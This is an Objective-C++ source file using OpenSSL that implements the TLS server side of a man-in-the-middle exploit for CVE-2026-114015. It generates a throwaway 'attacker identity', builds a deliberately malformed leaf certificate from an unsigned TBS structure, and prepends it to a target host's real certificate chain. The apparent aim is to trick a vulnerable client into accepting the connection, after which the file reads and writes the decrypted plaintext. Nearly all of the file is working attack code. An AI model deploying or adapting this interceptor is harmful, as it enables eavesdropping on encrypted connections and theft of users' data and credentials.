#import "CVE114015TLSServerCore.h"
#import "CVE114015Common.h"

#include <openssl/bio.h>
#include <openssl/err.h>
#include <openssl/evp.h>
#include <openssl/ssl.h>
#include <openssl/x509.h>
#include <openssl/x509v3.h>

#include <arpa/inet.h>
#include <mutex>
#include <stdlib.h>
#include <string.h>
#include <utility>
#include <vector>

namespace {

struct CVEAttackerIdentity {
    EVP_PKEY *privateKey = nullptr;
    X509 *dummyCertificate = nullptr;
    std::vector<unsigned char> malformedLeaf;
};

CVEAttackerIdentity *gIdentity = nullptr;
std::once_flag gIdentityOnce;

void CVE114015ReleaseIdentity()
{
    if (gIdentity == nullptr)
        return;
    EVP_PKEY_free(gIdentity->privateKey);
    X509_free(gIdentity->dummyCertificate);
    delete gIdentity;
    gIdentity = nullptr;
}

bool CVE114015ReadDERLength(const std::vector<unsigned char> &data,
    size_t &position, size_t &length, size_t &headerLength)
{
    if (position >= data.size())
        return false;
    const size_t start = position;
    const unsigned char first = data[position++];
    if ((first & 0x80U) == 0) {
        length = first;
        headerLength = position - start;
        return true;
    }
    const size_t count = first & 0x7fU;
    if (count == 0 || count > sizeof(size_t) || position + count > data.size())
        return false;
    length = 0;
    for (size_t index = 0; index < count; index++)
        length = (length << 8) | data[position++];
    headerLength = position - start;
    return true;
}

void CVE114015AppendDERLength(std::vector<unsigned char> &output, size_t length)
{
    if (length < 0x80) {
        output.push_back(static_cast<unsigned char>(length));
        return;
    }
    unsigned char encoded[sizeof(size_t)];
    size_t count = 0;
    while (length != 0) {
        encoded[count++] = static_cast<unsigned char>(length & 0xffU);
        length >>= 8;
    }
    output.push_back(static_cast<unsigned char>(0x80U | count));
    while (count > 0)
        output.push_back(encoded[--count]);
}

bool CVE114015BuildMalformedLeaf(const std::vector<unsigned char> &dummyDER,
    std::vector<unsigned char> &malformed)
{
    if (dummyDER.empty() || dummyDER[0] != 0x30)
        return false;
    size_t position = 1, outerLength = 0, outerHeader = 0;
    if (!CVE114015ReadDERLength(dummyDER, position, outerLength, outerHeader)
        || position + outerLength != dummyDER.size())
        return false;
    const size_t tbsStart = position;
    if (tbsStart >= dummyDER.size() || dummyDER[tbsStart] != 0x30)
        return false;
    size_t tbsPosition = tbsStart + 1, tbsLength = 0, tbsHeader = 0;
    if (!CVE114015ReadDERLength(dummyDER, tbsPosition, tbsLength, tbsHeader)
        || tbsPosition + tbsLength > dummyDER.size())
        return false;
    const size_t tbsTotal = (tbsPosition - tbsStart) + tbsLength;
    malformed.clear();
    malformed.reserve(tbsTotal + 1 + sizeof(size_t));
    malformed.push_back(0x30);
    CVE114015AppendDERLength(malformed, tbsTotal);
    malformed.insert(malformed.end(), dummyDER.begin() + tbsStart,
        dummyDER.begin() + tbsStart + tbsTotal);
    return true;
}

bool CVE114015GenerateIdentity()
{
    EVP_PKEY_CTX *keyContext = nullptr;
    EVP_PKEY *key = nullptr;
    X509 *certificate = nullptr;
    X509_NAME *name = nullptr;
    unsigned char *certificateDER = nullptr;
    int certificateDERLength = 0;
    int failureStage = 0;
    bool ok = false;

    failureStage = 1;
    keyContext = EVP_PKEY_CTX_new_id(EVP_PKEY_RSA, nullptr);
    if (keyContext == nullptr
        || EVP_PKEY_keygen_init(keyContext) <= 0
        || EVP_PKEY_CTX_set_rsa_keygen_bits(keyContext, 2048) <= 0
        || EVP_PKEY_keygen(keyContext, &key) <= 0) {
        goto cleanup;
    }

    failureStage = 2;
    certificate = X509_new_ex(nullptr, nullptr);
    if (certificate == nullptr
        || X509_set_version(certificate, 2) != 1
        || ASN1_INTEGER_set(X509_get_serialNumber(certificate), 1) != 1
        || X509_gmtime_adj(X509_getm_notBefore(certificate), -3600) == nullptr
        || X509_gmtime_adj(X509_getm_notAfter(certificate), 86400L * 365)
            == nullptr
        || X509_set_pubkey(certificate, key) != 1)
        goto cleanup;

    failureStage = 3;
    name = X509_get_subject_name(certificate);
    if (name == nullptr
        || X509_NAME_add_entry_by_txt(name, "CN", MBSTRING_ASC,
               reinterpret_cast<const unsigned char *>(
                   "CVE-2026-114015 temporary identity"),
               -1, -1, 0) != 1
        || X509_set_issuer_name(certificate, name) != 1
        || X509_sign(certificate, key, EVP_sha256()) <= 0)
        goto cleanup;

    failureStage = 4;
    certificateDERLength = i2d_X509(certificate, &certificateDER);
    if (certificateDERLength <= 0)
        goto cleanup;

    {
        failureStage = 5;
        std::vector<unsigned char> dummy(
            certificateDER, certificateDER + certificateDERLength);
        std::vector<unsigned char> malformed;
        if (!CVE114015BuildMalformedLeaf(dummy, malformed))
            goto cleanup;
        failureStage = 6;
        gIdentity = new CVEAttackerIdentity();
        gIdentity->privateKey = key;
        gIdentity->dummyCertificate = certificate;
        gIdentity->malformedLeaf = std::move(malformed);
        key = nullptr;
        certificate = nullptr;
        ok = true;
    }

 cleanup:
    if (!ok) {
        unsigned long error = ERR_peek_last_error();
        CVE114015Log(@"temporary identity generation failed stage=%d: %s",
            failureStage,
            error != 0
                ? ERR_reason_error_string(error)
                : "unknown OpenSSL error");
    }
    OPENSSL_free(certificateDER);
    X509_free(certificate);
    EVP_PKEY_free(key);
    EVP_PKEY_CTX_free(keyContext);
    return ok;
}

CVEAttackerIdentity *CVE114015GetIdentity()
{
    std::call_once(gIdentityOnce, []() {
        if (!CVE114015GenerateIdentity())
            gIdentity = nullptr;
        else
            atexit(CVE114015ReleaseIdentity);
    });
    return gIdentity;
}

int CVE114015SelectALPN(SSL *ssl,
    const unsigned char **out, unsigned char *outLength,
    const unsigned char *input, unsigned int inputLength, void *argument)
{
    const bool requireH2 = argument != nullptr;
    const unsigned char *selected = nullptr;
    unsigned char selectedLength = 0;
    size_t position = 0;

    (void)ssl;
    while (position < inputLength) {
        const size_t length = input[position++];
        if (length == 0 || position + length > inputLength)
            return SSL_TLSEXT_ERR_ALERT_FATAL;
        const unsigned char *protocol = input + position;
        if ((requireH2 && length == 2 && protocol[0] == 'h'
                && protocol[1] == '2')
            || (!requireH2 && length == 8
                && memcmp(protocol, "http/1.1", 8) == 0)) {
            selected = protocol;
            selectedLength = static_cast<unsigned char>(length);
            break;
        }
        position += length;
    }
    if (selected == nullptr)
        return SSL_TLSEXT_ERR_ALERT_FATAL;
    *out = selected;
    *outLength = selectedLength;
    return SSL_TLSEXT_ERR_OK;
}

bool CVE114015SelectedH2(SSL *ssl, bool *isH2)
{
    const unsigned char *protocol = nullptr;
    unsigned int length = 0;
    SSL_get0_alpn_selected(ssl, &protocol, &length);
    *isH2 = length == 2 && protocol != nullptr && protocol[0] == 'h'
        && protocol[1] == '2';
    return *isH2;
}

} // namespace

@interface CVE114015TLSServerCore () {
    SSL *_ssl;
    BIO *_readBIO;
    BIO *_writeBIO;
    NSString *_serverName;
    BOOL _enableH2;
    BOOL _ready;
    BOOL _closed;
    NSError *_error;
}
@end

@implementation CVE114015TLSServerCore

+ (BOOL)chain:(NSArray<NSData *> *)chain matchesHost:(NSString *)host
{
    if (chain.count == 0 || host.length == 0)
        return NO;
    NSData *leaf = chain.firstObject;
    const unsigned char *cursor =
        static_cast<const unsigned char *>(leaf.bytes);
    const unsigned char *start = cursor;
    X509 *certificate = d2i_X509(nullptr, &cursor,
        static_cast<long>(leaf.length));
    if (certificate == nullptr || cursor != start + leaf.length)
        return NO;

    const char *hostname = host.UTF8String;
    struct in_addr ipv4;
    struct in6_addr ipv6;
    BOOL isIP = inet_pton(AF_INET, hostname, &ipv4) == 1
        || inet_pton(AF_INET6, hostname, &ipv6) == 1;
    const int result = isIP
        ? X509_check_ip_asc(certificate, hostname, 0)
        : X509_check_host(certificate, hostname, strlen(hostname),
              X509_CHECK_FLAG_NO_PARTIAL_WILDCARDS, nullptr);
    X509_free(certificate);
    return result == 1;
}

- (nullable instancetype)initWithServerName:(NSString *)serverName
    enableH2:(BOOL)enableH2 realChain:(NSArray<NSData *> *)realChain
{
    self = [super init];
    if (self == nil)
        return nil;
    _serverName = [serverName copy];
    _enableH2 = enableH2;

    CVEAttackerIdentity *identity = CVE114015GetIdentity();
    if (identity == nullptr || realChain.count == 0 || realChain.count > 63) {
        [self failWithCode:1 message:@"temporary identity or real chain unavailable"];
        return nil;
    }

    SSL_CTX *context = nullptr;
    SSL *ssl = nullptr;
    std::vector<const unsigned char *> ders;
    std::vector<size_t> lengths;
    size_t total = identity->malformedLeaf.size();
    ders.reserve(realChain.count + 1);
    lengths.reserve(realChain.count + 1);
    ders.push_back(identity->malformedLeaf.data());
    lengths.push_back(identity->malformedLeaf.size());
    for (NSData *certificate in realChain) {
        if (certificate.length == 0 || total > (16U << 20) - certificate.length) {
            [self failWithCode:2 message:@"real certificate chain is invalid"];
            return nil;
        }
        total += certificate.length;
        ders.push_back(static_cast<const unsigned char *>(certificate.bytes));
        lengths.push_back(certificate.length);
    }

    ERR_clear_error();
    context = SSL_CTX_new(TLS_server_method());
    if (context == nullptr
        || SSL_CTX_set_min_proto_version(context, TLS1_2_VERSION) != 1
        || SSL_CTX_set_max_proto_version(context, TLS1_3_VERSION) != 1
        || SSL_CTX_set_options(context,
               SSL_OP_NO_TICKET | SSL_OP_NO_RENEGOTIATION
                   | SSL_OP_NO_COMPRESSION) == 0) {
        goto setup_error;
    }
    SSL_CTX_set_session_cache_mode(context, SSL_SESS_CACHE_OFF);
    SSL_CTX_set_num_tickets(context, 0);
    SSL_CTX_set_recv_max_early_data(context, 0);
    SSL_CTX_set_max_early_data(context, 0);
    SSL_CTX_set1_cert_comp_preference(context, nullptr, 0);
    SSL_CTX_set_cipher_list(context,
        "ECDHE-RSA-AES128-GCM-SHA256:"
        "ECDHE-RSA-AES256-GCM-SHA384:"
        "ECDHE-RSA-CHACHA20-POLY1305");
    SSL_CTX_set_ciphersuites(context,
        "TLS_AES_128_GCM_SHA256:"
        "TLS_AES_256_GCM_SHA384:"
        "TLS_CHACHA20_POLY1305_SHA256");
    SSL_CTX_set_alpn_select_cb(context, CVE114015SelectALPN,
        enableH2 ? reinterpret_cast<void *>(1) : nullptr);
    if (SSL_CTX_use_certificate(context, identity->dummyCertificate) != 1
        || SSL_CTX_use_PrivateKey(context, identity->privateKey) != 1
        || SSL_CTX_check_private_key(context) != 1)
        goto setup_error;

    ssl = SSL_new(context);
    SSL_CTX_free(context);
    context = nullptr;
    if (ssl == nullptr
        || !CVE114015_SSL_set_raw_cert_chain(ssl, ders.data(),
               lengths.data(), lengths.size())) {
        goto setup_error;
    }
    SSL_set_accept_state(ssl);

    _readBIO = BIO_new(BIO_s_mem());
    _writeBIO = BIO_new(BIO_s_mem());
    if (_readBIO == nullptr || _writeBIO == nullptr)
        goto setup_error;
    SSL_set_bio(ssl, _readBIO, _writeBIO);
    _ssl = ssl;
    CVE114015Log(@"TLS core init host=%@ real=%lu malformed=%lu alpn=%d",
        serverName, static_cast<unsigned long>(realChain.count),
        static_cast<unsigned long>(identity->malformedLeaf.size()),
        enableH2);
    return self;

 setup_error:;
    unsigned long opensslError = ERR_peek_last_error();
    NSString *detail = opensslError != 0
        ? [NSString stringWithUTF8String:ERR_reason_error_string(opensslError)]
        : @"OpenSSL server initialization failed";
    SSL_free(ssl);
    SSL_CTX_free(context);
    [self failWithCode:3 message:detail ?: @"OpenSSL server initialization failed"];
    return nil;
}

- (BOOL)isReady
{
    return _ready;
}

- (BOOL)isClosed
{
    return _closed;
}

- (NSError *)error
{
    return _error;
}

- (NSUInteger)pendingInput
{
    return _readBIO != nullptr
        ? static_cast<NSUInteger>(BIO_ctrl_pending(_readBIO)) : 0;
}

- (NSUInteger)pendingOutput
{
    return _writeBIO != nullptr
        ? static_cast<NSUInteger>(BIO_ctrl_pending(_writeBIO)) : 0;
}

- (void)failWithCode:(NSInteger)code message:(NSString *)message
{
    if (_closed)
        return;
    _closed = YES;
    _ready = NO;
    _error = [NSError errorWithDomain:@"CVE114015MITM"
        code:code
        userInfo:@{NSLocalizedDescriptionKey: message ?: @"TLS failure"}];
    CVE114015Log(@"TLS server failure code=%ld reason=%@",
        (long)code, message ?: @"TLS failure");
}

- (void)receiveCiphertext:(NSData *)data
{
    if (_closed || _ssl == nullptr || data.length == 0)
        return;
    size_t written = 0;
    if (BIO_write_ex(_readBIO, data.bytes, data.length, &written) != 1
        || written != data.length) {
        [self failWithCode:10 message:@"TLS input BIO write failed"];
    }
}

- (void)handshake
{
    if (_closed || _ssl == nullptr)
        return;
    ERR_clear_error();
    const int result = SSL_accept(_ssl);
    if (result == 1) {
        bool selectedH2 = false;
        CVE114015SelectedH2(_ssl, &selectedH2);
        if (_enableH2 && !selectedH2) {
            [self failWithCode:11 message:@"HTTP/2 ALPN negotiation mismatch"];
            return;
        }
        _ready = YES;
        CVE114015Log(@"TLS handshake ready host=%@ h2=%d", _serverName,
            selectedH2);
        return;
    }
    const int error = SSL_get_error(_ssl, result);
    if (error == SSL_ERROR_WANT_READ || error == SSL_ERROR_WANT_WRITE)
        return;
    const unsigned long opensslError = ERR_peek_last_error();
    NSString *detail = opensslError != 0
        ? [NSString stringWithUTF8String:ERR_reason_error_string(opensslError)]
        : @"TLS handshake failed";
    [self failWithCode:12 message:detail ?: @"TLS handshake failed"];
}

- (NSData *)takeCiphertext
{
    if (_writeBIO == nullptr)
        return nil;
    const size_t pending = BIO_ctrl_pending(_writeBIO);
    if (pending == 0)
        return nil;
    NSMutableData *data = [NSMutableData dataWithLength:pending];
    size_t readBytes = 0;
    if (BIO_read_ex(_writeBIO, data.mutableBytes, pending, &readBytes) != 1
        || readBytes != pending) {
        [self failWithCode:13 message:@"TLS output BIO read failed"];
        return nil;
    }
    return data;
}

- (NSData *)readUpTo:(NSUInteger)length
{
    if (_closed || !_ready || _ssl == nullptr || length == 0)
        return nil;
    if (!SSL_has_pending(_ssl)
        && (_readBIO == nullptr || BIO_ctrl_pending(_readBIO) == 0))
        return nil;
    NSUInteger constrainedLength = MIN(length, static_cast<NSUInteger>(16384));
    NSMutableData *data = [NSMutableData dataWithLength:constrainedLength];
    size_t readBytes = 0;
    ERR_clear_error();
    if (SSL_read_ex(_ssl, data.mutableBytes, constrainedLength, &readBytes)
        != 1) {
        const int error = SSL_get_error(_ssl, 0);
        if (error != SSL_ERROR_WANT_READ && error != SSL_ERROR_WANT_WRITE) {
            [self failWithCode:14 message:@"TLS plaintext read failed"];
        }
        return nil;
    }
    data.length = readBytes;
    return data;
}

- (NSUInteger)writeBytes:(const void *)bytes length:(NSUInteger)length
{
    if (_closed || !_ready || _ssl == nullptr || bytes == nullptr)
        return 0;
    size_t written = 0;
    ERR_clear_error();
    if (SSL_write_ex(_ssl, bytes, length, &written) != 1) {
        const int error = SSL_get_error(_ssl, 0);
        if (error != SSL_ERROR_WANT_READ && error != SSL_ERROR_WANT_WRITE)
            [self failWithCode:15 message:@"TLS plaintext write failed"];
        return 0;
    }
    return written;
}

- (void)shutdown
{
    if (_ssl == nullptr)
        return;
    ERR_clear_error();
    SSL_shutdown(_ssl);
}

- (void)dealloc
{
    if (_ssl != nullptr) {
        SSL_free(_ssl);
        _ssl = nullptr;
    }
}

@end
